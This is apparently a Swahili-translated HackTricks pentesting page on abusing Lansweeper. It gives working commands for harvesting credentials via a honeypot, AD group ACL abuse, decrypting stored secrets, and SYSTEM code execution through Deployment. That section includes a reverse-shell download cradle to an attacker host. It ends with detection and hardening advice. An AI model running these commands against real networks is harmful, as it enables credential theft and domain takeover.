# <span class="translation-source-anchor" id="lansweeper-abuse-credential-harvesting-secrets-decryption-and-deployment-rce"></span>Matumizi Mabaya ya Lansweeper: Uvunaji wa Sifa za Kuingia, Usimbuaji wa Siri, na RCE ya Usambazaji

{{#include ../../banners/hacktricks-training.md}}

Lansweeper ni jukwaa la ugunduzi na orodha ya rasilimali za TEHAMA ambalo kwa kawaida husakinishwa kwenye Windows na kuunganishwa na Active Directory. Sifa za kuingia zilizosanidiwa katika Lansweeper hutumiwa na injini zake za uchanganuzi kuthibitisha utambulisho kwenye rasilimali kupitia itifaki kama SSH, SMB/WMI na WinRM. Mipangilio isiyo sahihi mara nyingi huruhusu:

- Kukusanya sifa za kuingia kwa kuelekeza lengwa la uchanganuzi kwenye seva pangishi inayodhibitiwa na mshambuliaji (honeypot)
- Matumizi mabaya ya ACL za AD zinazofichuliwa na vikundi vinavyohusiana na Lansweeper ili kupata ufikiaji wa mbali
- Usimbuaji wa siri zilizosanidiwa katika Lansweeper kwenye seva pangishi (mifuatano ya muunganisho na sifa za kuingia zilizohifadhiwa za uchanganuzi)
- Utekelezaji wa msimbo kwenye vituo vya mwisho vinavyodhibitiwa kupitia kipengele cha Deployment (mara nyingi huendeshwa kama SYSTEM)

Ukurasa huu unatoa muhtasari wa taratibu na amri za vitendo ambazo washambuliaji hutumia vibaya tabia hizi wakati wa shughuli za usalama.

## <span class="translation-source-anchor" id="1-harvest-scanning-credentials-via-honeypot-ssh-example"></span>1) Vuna sifa za kuingia za uchanganuzi kupitia honeypot (mfano wa SSH)

Wazo: unda Lengo la Uchanganuzi linaloelekeza kwenye seva pangishi yako na ulihusishe na Sifa za Kuingia za Uchanganuzi zilizopo. Uchanganuzi utakapoendeshwa, Lansweeper itajaribu kuthibitisha utambulisho kwa kutumia sifa hizo za kuingia, na honeypot yako itazikusanya.<sup>[[1]](#references)</sup>

Muhtasari wa hatua (kiolesura cha wavuti):
- Uchanganuzi → Malengo ya Uchanganuzi → Ongeza Lengo la Uchanganuzi
  - Aina: Masafa ya IP (au IP Moja) = IP yako ya VPN
  - Sanidi mlango wa SSH uweze kufikiwa (kwa mfano, 2022 ikiwa 22 imezuiwa)
  - Zima ratiba na upange kuanzisha mwenyewe
- Uchanganuzi → Sifa za Kuingia za Uchanganuzi → hakikisha kuwa kuna sifa za Linux/SSH; zihusishe na lengo jipya (washa zote inapohitajika)
- Bofya “Changanua sasa” kwenye lengo
- Endesha honeypot ya SSH na upate jina la mtumiaji/nenosiri lililojaribiwa

Mfano wa kutumia sshesame:<sup>[[2]](#references)</sup>

```yaml
# sshesame.yaml
server:
  listen_address: 0.0.0.0:2022
```

```bash
# Prefer a current release/container; the package in Debian-derived repositories may be stale
sshesame -config sshesame.yaml

# Or run the maintained container image
docker run --rm -it -p 2022:2022 \
  -v "$PWD/sshesame.yaml:/config.yaml:ro" ghcr.io/jaksi/sshesame
# Expect client banner similar to RebexSSH and cleartext creds
# authentication for user "svc_inventory_lnx" with password "<password>" accepted
# connection with client version "SSH-2.0-RebexSSH_5.0.x" established
```

Thibitisha sifa za kuingia zilizokusanywa dhidi ya huduma za DC:

```bash
# SMB/LDAP/WinRM checks (NetExec)
netexec smb   inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec ldap  inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Vidokezo
- Itifaki nyingine si sawa na hii: kisikilizaji cha SMB/WinRM kwa kawaida hupata jibu la changamoto ya NTLM badala ya nenosiri la maandishi wazi. Uwezo wa kulivunja au kulipeleka kwa relay hutegemea ulinzi wa itifaki iliyokubaliwa; angalia [sumu ya mtandao na mashambulizi ya relay](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md). Uthibitishaji wa SSH kwa nenosiri kwa kawaida ndiyo hali rahisi zaidi ya kupata nenosiri la maandishi wazi.
- Uthibitishaji wa SSH kwa kutumia ufunguo wa umma huonyesha jina la mtumiaji na alama ya kidole ya ufunguo wa umma kwa seva, **si** ufunguo wa faragha au kaulisiri yake. Rejesha taarifa za kuingia zinazotumia funguo kutoka kwenye seva ya Lansweeper iliyoathiriwa badala ya kutarajia honeypot izifichue.<sup>[[2]](#references)</sup>
- Vichanganuzi vingi hujitambulisha kwa mabango mahususi ya mteja (kwa mfano, RebexSSH) na hujaribu kutekeleza amri zisizo na madhara (uname, whoami, n.k.).

### <span class="translation-source-anchor" id="credential-selection-order-matters"></span>Mpangilio wa kuchagua vitambulisho ni muhimu

Unapochanganua tena, Lansweeper hujaribu kwanza tena kitambulisho kilichofaulu mara ya mwisho kwa kipengee hicho, kisha vitambulisho vilivyopangwa wazi kwa mpangilio vilivyosanidiwa, na hatimaye kitambulisho cha jumla cha aina hiyo hiyo. Kwa hivyo, kwa kawaida chombo cha honeypot kinachokubali uthibitishaji wa kwanza wa nenosiri hakitaona vitambulisho vya baadaye vya ziada; wakati wa tathmini iliyoidhinishwa ya njia ya vitambulisho, rekodi na ukatae majaribio ikiwa lengo ni kuthibitisha mfuatano mzima wa njia za ziada.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="2-ad-acl-abuse-gain-remote-access-by-adding-yourself-to-an-app-admin-group"></span>2) Matumizi mabaya ya ACL za AD: pata ufikiaji wa mbali kwa kujiongeza kwenye kundi la wasimamizi wa programu

Tumia BloodHound kuorodhesha haki zinazotumika za akaunti iliyoathiriwa. Jambo linalopatikana mara nyingi ni kundi mahususi la kichanganuzi au programu (kwa mfano, “Lansweeper Discovery”) lenye ruhusa ya GenericAll juu ya kundi lenye mamlaka ya juu (kwa mfano, “Lansweeper Admins”). Ikiwa kundi hilo lenye mamlaka ya juu pia ni mwanachama wa “Remote Management Users”, WinRM itapatikana pindi tu tutakapojiongeza.<sup>[[1]](#references)[[5]](#references)</sup>

Mifano ya ukusanyaji:

```bash
# NetExec collection with LDAP
netexec ldap inventory.sweep.vl -u svc_inventory_lnx -p '<password>' --bloodhound -c All --dns-server <DC_IP>

# RustHound-CE collection (zip for BH CE import)
rusthound-ce --domain sweep.vl -u svc_inventory_lnx -p '<password>' -c All --zip
```

Tumia BloodyAD kutumia GenericAll kwenye kundi (Linux):<sup>[[4]](#references)</sup>

```bash
# Add our user into the target group
bloodyAD --host inventory.sweep.vl -d sweep.vl -u svc_inventory_lnx -p '<password>' \
  add groupMember "Lansweeper Admins" svc_inventory_lnx

# Confirm WinRM access if the group grants it
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Kisha fungua ganda shirikishi:

```bash
evil-winrm -i inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Kidokezo: Shughuli za Kerberos hutegemea muda. Ukipata KRB_AP_ERR_SKEW, sawazisha muda na DC kwanza:

```bash
sudo ntpdate <dc-fqdn-or-ip>   # or rdate -n <dc-ip>
```

## <span class="translation-source-anchor" id="3-decrypt-lansweeper-configured-secrets-on-the-host"></span>3) Fichua siri zilizosanidiwa na Lansweeper kwenye seva pangishi

Kwenye seva ya Lansweeper, tovuti ya ASP.NET kwa kawaida huhifadhi mfuatano wa muunganisho uliosimbwa kwa njia fiche na ufunguo linganifu unaotumiwa na programu. Ukiwa na ufikiaji unaofaa wa ndani, unaweza kusimbua mfuatano wa muunganisho wa DB na kisha kutoa vitambulisho vilivyohifadhiwa vya uchanganuzi.<sup>[[1]](#references)</sup>

Maeneo ya kawaida:
- Mipangilio ya wavuti: `C:\Program Files (x86)\Lansweeper\Website\web.config`
  - `<connectionStrings configProtectionProvider="DataProtectionConfigurationProvider">` … `<EncryptedData>…`
- Ufunguo wa programu: `C:\Program Files (x86)\Lansweeper\Key\Encryption.txt`

Tumia SharpLansweeperDecrypt kufanya usimbuaji na utoaji wa vitambulisho vilivyohifadhiwa kiotomatiki. Bila hoja zozote, programu inayotekelezwa kwa sasa husimbua `web.config`, huunganisha kwenye hifadhidata na kutoa vitambulisho vyote vya uchanganuzi vilivyosaniwa; `-e` pia huruhusu usimbuaji wa nje au wa mikono wakati thamani iliyosimbwa na faili ya ufunguo tayari zinapatikana:<sup>[[3]](#references)</sup>

```powershell
# Automatic: use the default web.config and Encryption.txt locations
.\SharpLansweeperDecrypt.exe

# Manual: decrypt one database value with an explicit key file
.\SharpLansweeperDecrypt.exe -e '<encrypted-base64-value>' `
  -p 'C:\Program Files (x86)\Lansweeper\Key\Encryption.txt'

# The repository also provides LansweeperDecrypt.ps1 when loading .NET tooling is unsuitable
powershell -ExecutionPolicy Bypass -File .\LansweeperDecrypt.ps1
```

Matokeo yanayotarajiwa yanajumuisha maelezo ya muunganisho wa DB na vitambulisho vya uchanganuzi vilivyo katika maandishi wazi, kama vile akaunti za Windows na Linux zinazotumiwa katika mazingira yote. Mara nyingi akaunti hizi huwa na haki za juu za ndani kwenye seva pangishi za kikoa:

```text
Inventory Windows  SWEEP\svc_inventory_win  <StrongPassword!>
Inventory Linux    svc_inventory_lnx        <StrongPassword!>
```

Tumia vitambulisho vya uchanganuzi vya Windows vilivyopatikana ili kupata ufikiaji wa mamlaka ya juu:

```bash
netexec winrm inventory.sweep.vl -u svc_inventory_win -p '<StrongPassword!>'
# Typically local admin on the Lansweeper-managed host; often Administrators on DCs/servers
```

## <span class="translation-source-anchor" id="4-lansweeper-deployment--system-rce"></span>4) Usambazaji wa Lansweeper → Utekelezaji wa msimbo wa mbali kama SYSTEM

Ukiwa mwanachama wa “Lansweeper Admins”, kiolesura cha wavuti huonyesha sehemu za Deployment na Configuration. Chini ya Deployment → Deployment packages, unaweza kuunda vifurushi vinavyoendesha amri zozote kwenye vifaa lengwa. Lansweeper hutumia kitambulisho cha uchanganuzi chenye haki za msimamizi kufikia Task Scheduler ya kifaa lengwa na `C$`, kisha huunda kazi ya usambazaji. Kifurushi kinapotumia hali ya uendeshaji ya **System Account** , mzigo wa programu huendeshwa kama `NT AUTHORITY\SYSTEM`; hali nyingine za uendeshaji zinaweza kutumia kitambulisho cha uchanganuzi kilichowekwa au mtumiaji aliyeingia kwa sasa, kwa hivyo thibitisha hali iliyochaguliwa badala ya kudhani kuwa ni SYSTEM.<sup>[[1]](#references)[[7]](#references)</sup>

Hatua kuu:
- Unda kifurushi kipya cha Deployment kinachoendesha amri moja ya PowerShell au cmd (reverse shell, kuongeza mtumiaji, n.k.).
- Lenga kifaa unachotaka (kwa mfano, DC/kompyuta mwenyeji ambako Lansweeper inaendeshwa) na ubofye Deploy/Run now.
- Pokea shell yako ikiwa SYSTEM.

Mifano ya mizigo ya programu (PowerShell):

```powershell
# Simple test
powershell -nop -w hidden -c "whoami > C:\Windows\Temp\ls_whoami.txt"

# Reverse shell example (adapt to your listener)
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://<attacker>/rs.ps1')"
```

OPSEC
- Vitendo vya usambazaji huacha alama nyingi na huacha kumbukumbu katika Lansweeper na kumbukumbu za matukio za Windows. Vitumie kwa busara.

### <span class="translation-source-anchor" id="deployment-artifacts-and-a-second-credential-exposure-point"></span>Mabaki ya usambazaji na sehemu nyingine ya kufichuka kwa vitambulisho

Kichanganuzi huandika programu yake inayoweza kutekelezwa ya usambazaji kwenye `C:\Windows\LSDeployment` kupitia `C$`. Faili za vifurushi kwa kawaida husomwa kutoka `DefaultPackageShare$`, inayohifadhiwa kwenye `C:\Program Files (x86)\Lansweeper\PackageShare`, au kutoka kwenye hifadhi ya vifurushi mahususi kwa masafa ya IP. Muhimu zaidi, Lansweeper inaeleza kuwa kitambulisho cha hifadhi ya vifurushi huhifadhiwa kwa **muundo uliosimbwa kwa njia inayoweza kurejeshwa kwenye sajili ya kila kompyuta inayopokea usambazaji**. Chukulia kifaa kinachosimamiwa kilichoathiriwa kuwa kinaweza kufichua akaunti ya hifadhi hiyo, na kagua saraka ya usambazaji, historia ya kazi zilizopangwa na hifadhi za vifurushi zilizosanidiwa unapojenga upya shughuli za Lansweeper.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>Ugunduzi na uimarishaji wa usalama

- Zuia au ondoa uorodheshaji wa SMB usiohitaji uthibitishaji. Fuatilia mzunguko wa RID na ufikiaji usio wa kawaida wa hifadhi za Lansweeper.
- Udhibiti wa trafiki inayotoka: zuia au punguza sana SSH/SMB/WinRM inayotoka kutoka kwa mifumo ya vichanganuzi. Toa tahadhari kuhusu milango isiyo ya kawaida (kwa mfano, 2022) na mabango yasiyo ya kawaida ya mteja kama Rebex.
- Linda `Website\\web.config` na `Key\\Encryption.txt`. Hamishia siri kwenye hifadhi salama ya siri na uzibadilishe zikifichuka. Zingatia akaunti za huduma zenye ruhusa za chini kabisa na gMSA inapowezekana.
- Ufuatiliaji wa AD: toa tahadhari kuhusu mabadiliko kwenye makundi yanayohusiana na Lansweeper (kwa mfano, “Lansweeper Admins”, “Remote Management Users”) na mabadiliko ya ACL yanayotoa uanachama wa GenericAll/Write kwenye makundi yenye haki za juu.
- Kagua uundaji/mabadiliko/utekelezaji wa vifurushi vya Deployment na ulinganishe kazi mpya za mbali zilizopangwa na maandishi kwenye `C:\Windows\LSDeployment`; toa tahadhari vifurushi vinapoanzisha `cmd.exe`/`powershell.exe` au miunganisho isiyotarajiwa inayotoka.
- Wape vitambulisho vya hifadhi ya vifurushi ruhusa ya **Kusoma na Kutekeleza** pekee na usivitumie tena kwa usimamizi. Pendelea uorodheshaji unaotegemea wakala inapowezekana: ikiwa kompyuta zote zitachanganuliwa na wakala na moduli ya usambazaji haitatumika, Lansweeper haihitaji kuhifadhi vitambulisho vya uchanganuzi wa kompyuta.<sup>[[6]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="related-topics"></span>Mada zinazohusiana
- [Uhesabuji wa SMB/LSA/SAMR na mzunguko wa RID](../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md)
- [Uthibitishaji wa Kerberos na mambo ya kuzingatia kuhusu tofauti ya saa](kerberos-authentication.md)
- [Uchambuzi wa njia za BloodHound](bloodhound.md)
- [Matumizi ya WinRM na uhamaji wa pembeni](../lateral-movement/winrm.md)



## <span class="translation-source-anchor" id="references"></span>Marejeleo
- [1] [HTB: Sweep — Kutumia vibaya uchanganuzi wa Lansweeper, ACL za AD na siri ili kumiliki DC (0xdf)](https://0xdf.gitlab.io/2025/08/14/htb-sweep.html)
- [2] [sshesame (honeypot ya SSH)](https://github.com/jaksi/sshesame)
- [3] [SharpLansweeperDecrypt](https://github.com/Yeeb1/SharpLansweeperDecrypt)
- [4] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [5] [BloodHound CE](https://github.com/SpecterOps/BloodHound)
- [6] [Unda na upange ramani ya vitambulisho vya uchanganuzi — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/create-and-map-scanning-credentials)
- [7] [Mahitaji ya usambazaji — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/deployment-requirements)
{{#include ../../banners/hacktricks-training.md}}
